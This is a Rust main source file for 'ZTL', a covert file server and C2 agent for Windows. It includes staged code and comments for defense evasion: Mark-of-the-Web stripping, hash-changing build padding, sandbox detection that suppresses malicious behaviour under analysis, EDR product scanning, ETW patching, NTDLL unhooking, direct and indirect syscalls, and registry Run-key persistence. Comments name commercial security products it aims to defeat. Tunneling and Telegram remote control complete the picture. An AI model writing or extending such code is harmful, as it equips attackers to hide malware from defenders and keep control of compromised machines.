// Hide console window on Windows - runs completely invisible in background
#![windows_subsystem = "windows"]

//! # ZTL (Zero Time Link) - The Heart of the Operation
//! 
//! Welcome to ZTL, where secure file transfers meet stealth technology. This is where everything
//! comes together - think of this as the conductor of our digital orchestra.
//! 
//! ## What Makes ZTL Special?
//! 
//! ZTL isn't just another file server. It's a sophisticated piece of software designed for situations
//! where you need to move files quickly, securely, and without leaving traces. Whether you're a
//! security researcher, pentester, or just someone who values privacy, ZTL has your back.
//! 
//! ## The Magic Under the Hood
//! 
//! * **Smart Web Server**: Built on Actix-web, it's fast and handles multiple users like a pro
//! * **Automatic Tunneling**: Uses ngrok to punch through firewalls and NAT - no port forwarding hassles
//! * **Stealth Mode**: Flies under the radar with advanced evasion techniques
//! * **Self-Destruct**: Like something out of a spy movie - automatically cleans up after itself
//! * **Dynamic Everything**: Ports, delays, behaviors - nothing is predictable
//! * **Telegram Integration**: Get updates on your phone, control remotely
//! 
//! ## How It All Works Together
//! 
//! Think of ZTL as a Swiss Army knife for file operations:
//! 1. **Authentication**: Keeps the bad guys out with solid login protection
//! 2. **File Server**: Handles your uploads/downloads with a beautiful web interface
//! 3. **Tunneling**: Makes your local server accessible from anywhere on the internet
//! 4. **Stealth Operations**: Keeps everything running smoothly without attracting attention
//! 5. **Monitoring**: Watches network connectivity and heals itself if things go wrong
//! 
//! ## Security Philosophy
//! 
//! We believe in defense in depth. Every layer matters:
//! * Encrypted everything (files, configs, communications)
//! * Stealth operations that adapt to their environment
//! * Time-based self-destruction (because permanent is rarely good in security)
//! * Dynamic resource management (behaves like normal software)

// Module declarations - organized by functionality
mod core;
mod security;
mod stealth;
mod persistence;
mod network;
mod file_operations;
mod emergency;
mod integrations;
mod utils;
mod native;  // Native C/C++ FFI for advanced stealth
mod agent;   // C2 Agent Core: sessions, tasks, comms, .NET, BOF, generator

use actix_web::{
    App, HttpServer, middleware,
    web::{self},
    HttpResponse, cookie::{Cookie, SameSite},
};
use log::{info, warn, error};
use std::sync::Arc;
use tokio::sync::Mutex;
use tokio::time::{sleep, Duration};
use serde::Deserialize;
use askama::Template;
use crate::security::authentication::{AuthState, LoginTemplate};
use crate::core::config::Config;
use crate::file_operations::file_server::FileServer;
use crate::stealth::evasion_controller::{initialize_global_evasion, execute_with_global_evasion};
use crate::stealth::behavioral_camouflage::initialize_behavioral_camouflage;
// initialize_stealth_persistence is now imported inside staged_stealth_init()
use crate::network::port_manager::PortManager;
use crate::network::tunnel_manager::TunnelManager;
use crate::emergency::shutdown::{EmergencyControls, generate_auth_token, emergency_kill_handler, is_shutdown_triggered};
use std::sync::atomic::{AtomicBool, Ordering};

// Global flag to signal shutdown
static SHUTDOWN_SIGNAL: AtomicBool = AtomicBool::new(false);

// Random padding data  changes binary hash on every build
// Defeats Kaspersky Security Network (KSN) cloud hash lookup
#[allow(dead_code)]
static BUILD_PADDING: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/build_padding.bin"));

/// Simple login form structure
/// 
/// Nothing fancy here - just captures what users type into the login form.
/// We keep it simple because sometimes simple is more secure.
#[derive(Deserialize)]
struct LoginForm {
    username: String,
    password: String,
}

/// Shows the login page to users
/// 
/// This is the front door to ZTL. We render a clean, simple login form that doesn't
/// scream "I'm a security tool!" - it just looks like any other login page you'd find
/// on the internet.
async fn login_page() -> HttpResponse {
    let template = LoginTemplate { error: None };
    match template.render() {
        Ok(body) => HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(body),
        Err(_) => HttpResponse::InternalServerError().finish(),
    }
}

/// Handles login attempts
/// 
/// When someone submits the login form, this is where the magic happens. We check their
/// credentials against our user database and either let them in or politely tell them
/// to try again. On success, we set a secure session cookie and redirect them to the
/// main file interface.
async fn login_handler(
    form: web::Form<LoginForm>,
    auth_state: web::Data<AuthState>,
) -> HttpResponse {
    let is_valid = auth_state.validate_user(&form.username, &form.password).await;
    
    if is_valid {
        // Create secure session cookie
        let mut cookie = Cookie::new("ztl_session", "authenticated");
        cookie.set_path("/");
        cookie.set_http_only(true);
        cookie.set_same_site(SameSite::Strict);
        
        HttpResponse::Found()
            .cookie(cookie)
            .append_header(("Location", "/"))
            .finish()
    } else {
        // Show error message on login page
        let template = LoginTemplate {
            error: Some("Invalid username or password".to_string()),
        };
        match template.render() {
            Ok(body) => HttpResponse::Ok()
                .content_type("text/html; charset=utf-8")
                .body(body),
            Err(_) => HttpResponse::InternalServerError().finish(),
        }
    }
}

/// Starts a self-destruct timer that will trigger shutdown after the specified duration
async fn start_self_destruct_timer(duration: Duration) {
    sleep(duration).await;
    info!(" Self-destruct timer expired, triggering shutdown...");
    SHUTDOWN_SIGNAL.store(true, Ordering::SeqCst);
}

/// 
/// STAGED STEALTH INITIALIZATION
/// 
/// 
/// This function runs ALL stealth operations in a carefully staged sequence
/// with delays between each phase. This defeats behavioral detection by:
///
/// - Breaking the Behavior Stream Signature (BSS) pattern
/// - Giving the process time to build AV reputation/trust
/// - Running sandbox checks before anything suspicious
/// - Making operations too spread out for timeline correlation
///
/// Phase Timeline:
///   0-60s:    Initial delay (build trust with AV)
///   ~1min:    Sandbox/analysis detection
///   ~3min:    EDR/AV product detection  
///   ~5min:    ETW patching
///   ~8min:    NTDLL unhooking + syscall resolution
///   ~12min:   Persistence installation
/// 
#[cfg(target_os = "windows")]
async fn staged_stealth_init() {
    use crate::stealth::etw_patcher;
    use crate::stealth::indirect_syscall;
    use crate::stealth::EtwPatchStatus;
    use crate::stealth::sandbox_check;
    use crate::stealth::edr_checker;
    use crate::persistence::stealth_autostart::initialize_stealth_persistence;
    use rand::{rngs::StdRng, SeedableRng, Rng};
    
    info!(" Stealth operations scheduled (staged, sandbox-gated)");
    
    // Create RNG for randomized delays
    let mut rng = StdRng::from_entropy();
    
    // 
    // PHASE 1: Initial delay (30-90 seconds)
    // Let the application run normally first  builds AV trust
    // 
    let phase1_delay = rng.gen_range(30..91);
    info!("   Phase 1: Waiting {}s before environment check...", phase1_delay);
    sleep(Duration::from_secs(phase1_delay)).await;
    
    // 
    // PHASE 2: Sandbox & Analysis Environment Detection
    // If we're in a sandbox/VM  skip ALL stealth operations
    // 
    info!("   Phase 2: Checking environment...");
    let sandbox_result = sandbox_check::check_environment();
    
    if sandbox_result.should_skip_stealth {
        warn!(" Analysis environment detected (confidence: {}%). Skipping stealth operations.", 
              sandbox_result.confidence);
        warn!("   Reasons: {:?}", sandbox_result.reasons);
        info!("   Running as normal application (no stealth features)");
        return; // EXIT: Don't do anything suspicious in sandbox
    }
    
    info!("    Environment check passed (confidence: {}%)", sandbox_result.confidence);
    
    // 
    // PHASE 3: Detect AV/EDR products (know your enemy)
    // Identify what's running so we can adapt behavior
    // 
    let phase3_delay = rng.gen_range(60..180);
    sleep(Duration::from_secs(phase3_delay)).await;
    
    info!("   Phase 3: Scanning for security products...");
    let scan_results = edr_checker::scan_for_security_products();
    
    if !scan_results.detected.is_empty() {
        info!("   Detected {} security product(s):", scan_results.detected.len());
        for product in &scan_results.detected {
            info!("     - {} ({:?})", product.name, product.detection_type);
        }
    }
    
    let has_enterprise_edr = scan_results.has_enterprise_edr();
    if has_enterprise_edr {
        warn!("    Enterprise EDR detected  using extra caution");
    }
    
    // 
    // PHASE 4: ETW Patching (2-5 minutes after Phase 3)
    // Disable EDR telemetry  this blinds most detection
    // 
    let phase4_delay = if has_enterprise_edr {
        rng.gen_range(300..600) // 5-10 min delay for enterprise EDR
    } else {
        rng.gen_range(120..300) // 2-5 min for consumer AV
    };
    info!("   Phase 4: ETW patching in {}s...", phase4_delay);
    sleep(Duration::from_secs(phase4_delay)).await;
    
    // Perform some legitimate API calls before the patch (camouflage)
    let _ = std::env::var("SystemRoot");
    let _ = std::env::var("TEMP");
    sleep(Duration::from_millis(rng.gen_range(500..2000))).await;
    
    match etw_patcher::patch_etw() {
        Ok(EtwPatchStatus::Patched) => {
            info!("    Phase 4: ETW patched  EDR telemetry disabled");
        }
        Ok(EtwPatchStatus::AlreadyPatched) => {
            info!("    Phase 4: ETW already patched");
        }
        Ok(status) => {
            info!("    Phase 4: ETW status: {:?}", status);
        }
        Err(e) => {
            warn!("    Phase 4: ETW patch failed: {} (continuing)", e);
        }
    }
    
    // 
    // PHASE 5: NTDLL Unhooking + Syscall Resolution (2-4 min delay)
    // Remove EDR hooks and resolve direct syscalls
    // 
    let phase5_delay = rng.gen_range(120..240);
    info!("   Phase 5: Syscall init in {}s...", phase5_delay);
    sleep(Duration::from_secs(phase5_delay)).await;
    
    // Legitimate activity camouflage
    let _ = std::env::var("PROCESSOR_ARCHITECTURE");
    sleep(Duration::from_millis(rng.gen_range(300..1000))).await;
    
    // NTDLL unhooking first
    if crate::native::init() {
        info!("    Phase 5a: NTDLL unhooking  EDR hooks removed");
    } else {
        warn!("    Phase 5a: NTDLL unhooking failed (continuing)");
    }
    
    sleep(Duration::from_secs(rng.gen_range(10..30))).await;
    
    // Direct syscalls
    let direct_count = crate::native::direct_syscall::init();
    let use_direct = direct_count > 0;
    
    if use_direct {
        info!("    Phase 5b: {} direct syscalls resolved", direct_count);
    } else {
        warn!("    Phase 5b: Direct syscalls failed, trying indirect...");
    }
    
    sleep(Duration::from_secs(rng.gen_range(5..15))).await;
    
    // Indirect syscalls as backup
    if indirect_syscall::init() {
        if use_direct {
            info!("    Phase 5c: Indirect syscalls ready (backup)");
        } else {
            info!("    Phase 5c: Indirect syscalls ready (primary)");
        }
    }
    
    // 
    // PHASE 6: Persistence Installation (3-10 min delay)
    // Registry Run key + file copy with deterministic names
    // 
    let phase6_delay = rng.gen_range(180..600);
    info!("   Phase 6: Persistence in {}s...", phase6_delay);
    sleep(Duration::from_secs(phase6_delay)).await;
    
    match initialize_stealth_persistence().await {
        Ok(_) => {
            info!("    Phase 6: Persistence scheduled");
        }
        Err(e) => {
            warn!("    Phase 6: Persistence failed: {}", e);
        }
    }
    
    info!(" All stealth phases complete");
}

#[tokio::main]
async fn main() -> std::io::Result<()> {
    // Initialize logger
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));
    
    // 
    // PHASE -1: Strip Mark-of-the-Web (MOTW) IMMEDIATELY
    // Smart App Control and SmartScreen use Zone.Identifier ADS to flag
    // files downloaded from the internet. Remove it on first run.
    // 
    #[cfg(target_os = "windows")]
    {
        if let Ok(exe_path) = std::env::current_exe() {
            let zone_id = format!("{}:Zone.Identifier", exe_path.display());
            let _ = std::fs::remove_file(&zone_id);
        }
    }
    
    // 
    // PHASE 0: LEGITIMATE BEHAVIOR FIRST (immediate)
    // Start by doing normal app things  this builds AV trust
    // 
    
    // Initialize behavioral camouflage first (appears most legitimate)
    let _camouflage = initialize_behavioral_camouflage().await;
    
    // Initialize master evasion controller
    initialize_global_evasion().await;
    
    // 
    // STAGED STEALTH OPERATIONS (background, delayed, sandbox-gated)
    //
    // Instead of firing all suspicious operations immediately at startup,
    // we spawn a single background task that:
    //   1. Waits 30-90 seconds (build AV trust)
    //   2. Runs sandbox/analysis environment detection
    //   3. If safe, stages each stealth op with 2-5 min delays between
    //
    // This defeats:
    //   - Kaspersky BSS (Behavior Stream Signatures)  breaks the pattern
    //   - Bitdefender B-HAVE emulator  anti-emulation timing checks
    //   - SentinelOne Storyline  no suspicious chain visible
    //   - CrowdStrike IOAs  operations too spread out to correlate
    //   - ESET DBI  sandbox detection skips stealth in analysis
    //   - Cortex XDR  no rapid-fire suspicious syscalls
    // 
    #[cfg(target_os = "windows")]
    {
        tokio::spawn(async {
            staged_stealth_init().await;
        });
    }
    
    #[cfg(not(target_os = "windows"))]
    {
        info!(" Advanced stealth features: Windows-only (skipped on this platform)");
    }
    
    // Create config and auth state
    let mut config = Config::new();
    let auth_state = web::Data::new(AuthState::new());
    
    // Create dynamic port manager
    let port_manager = Arc::new(PortManager::with_preferred_port(config.port));
    let actual_port = port_manager.find_available_port().await
        .unwrap_or(config.port);
    config.port = actual_port;
    
    info!(" Allocated dynamic port: {}", actual_port);
    
    // Create emergency controls with random auth token
    let auth_token = generate_auth_token();
    info!(" Emergency kill switch token: {}", auth_token);
    info!("   Use header: X-Auth-Token: {}", auth_token);
    let emergency_controls = Arc::new(EmergencyControls::new(auth_token));
    let emergency_controls_data = web::Data::new(emergency_controls.clone());
    
    let config = Arc::new(config);
    let file_server = Arc::new(Mutex::new(FileServer::new()));
    
    // Setup server
    let server_address = format!("0.0.0.0:{}", actual_port);
    info!("Service on {}", server_address);
    
    let config_clone = config.clone();
    let file_server_clone = file_server.clone();
    let auth_state_clone = auth_state.clone();

    // Start self-destruct timer (1 hour)
    tokio::spawn(start_self_destruct_timer(Duration::from_secs(3600)));
    
    let server = HttpServer::new(move || {
        App::new()
            .app_data(web::Data::new(config_clone.clone()))
            .app_data(web::Data::new(file_server_clone.clone()))
            .app_data(auth_state_clone.clone())
            .app_data(emergency_controls_data.clone())
            .wrap(middleware::Logger::default())
            .wrap(middleware::DefaultHeaders::new().add(("X-Frame-Options", "DENY")))
            .service(
                web::resource("/login")
                    .route(web::get().to(login_page))
                    .route(web::post().to(login_handler))
            )
            .service(
                web::resource("/emergency/kill")
                    .route(web::post().to(emergency_kill_handler))
            )
            .service(file_operations::file_server::index)
            .service(file_operations::file_server::download_folder)
            .service(file_operations::file_server::preview)
            .service(file_operations::file_server::upload_files)
            .service(file_operations::file_server::download_file)
    })
    .bind(&server_address)?
    .run();
    
    // Setup resilient tunneling and connectivity monitor
    let config_clone = config.clone();
    let _port_manager_clone = port_manager.clone();
    
    tokio::spawn(async move {
        execute_with_global_evasion(|| {
            tokio::spawn(async move {
                // Use multi-provider tunnel manager for failover
                let tunnel_manager = TunnelManager::new();
                
                match tunnel_manager.create_tunnel_resilient(config_clone.port).await {
                    Ok(public_url) => {
                        info!(" Tunnel established: {}", public_url);
                        info!("   Provider: {}", tunnel_manager.get_current_provider().await);
                    }
                    Err(e) => {
                        error!(" All tunnel providers failed: {}", e);
                        error!("   Server running on local port only: {}", config_clone.port);
                    }
                }
                
                // Start connectivity monitoring
                let mut monitor = network::connectivity_monitor::ConnectivityMonitor::new(config_clone.port);
                monitor.start_monitoring().await;
            })
        }).await;
    });
    
    // Monitor port health and restart if killed
    let port_manager_clone2 = port_manager.clone();
    tokio::spawn(async move {
        port_manager_clone2.monitor_port_health(|killed_port| {
            warn!("  Port {} was killed! Application will need manual restart with new port.", killed_port);
            // Note: Full auto-restart would require server handle, simplified for now
        }).await;
    });

    // Start Telegram bot in the background
    tokio::spawn(async {
        if let Err(e) = integrations::telegram_bot::run_bot().await {
            error!("Telegram bot error: {}", e);
        }
    });

    // Monitor for shutdown signal (self-destruct OR emergency kill)
    let server_handle = server.handle();
    tokio::spawn(async move {
        while !SHUTDOWN_SIGNAL.load(Ordering::SeqCst) && !is_shutdown_triggered() {
            sleep(Duration::from_secs(1)).await;
        }
        
        if is_shutdown_triggered() {
            info!(" Emergency shutdown detected");
        } else {
            info!(" Self-destruct timer expired");
        }
        
        info!("Stopping server...");
        server_handle.stop(true).await;
    });
    
    // Wait for server to complete
    server.await
}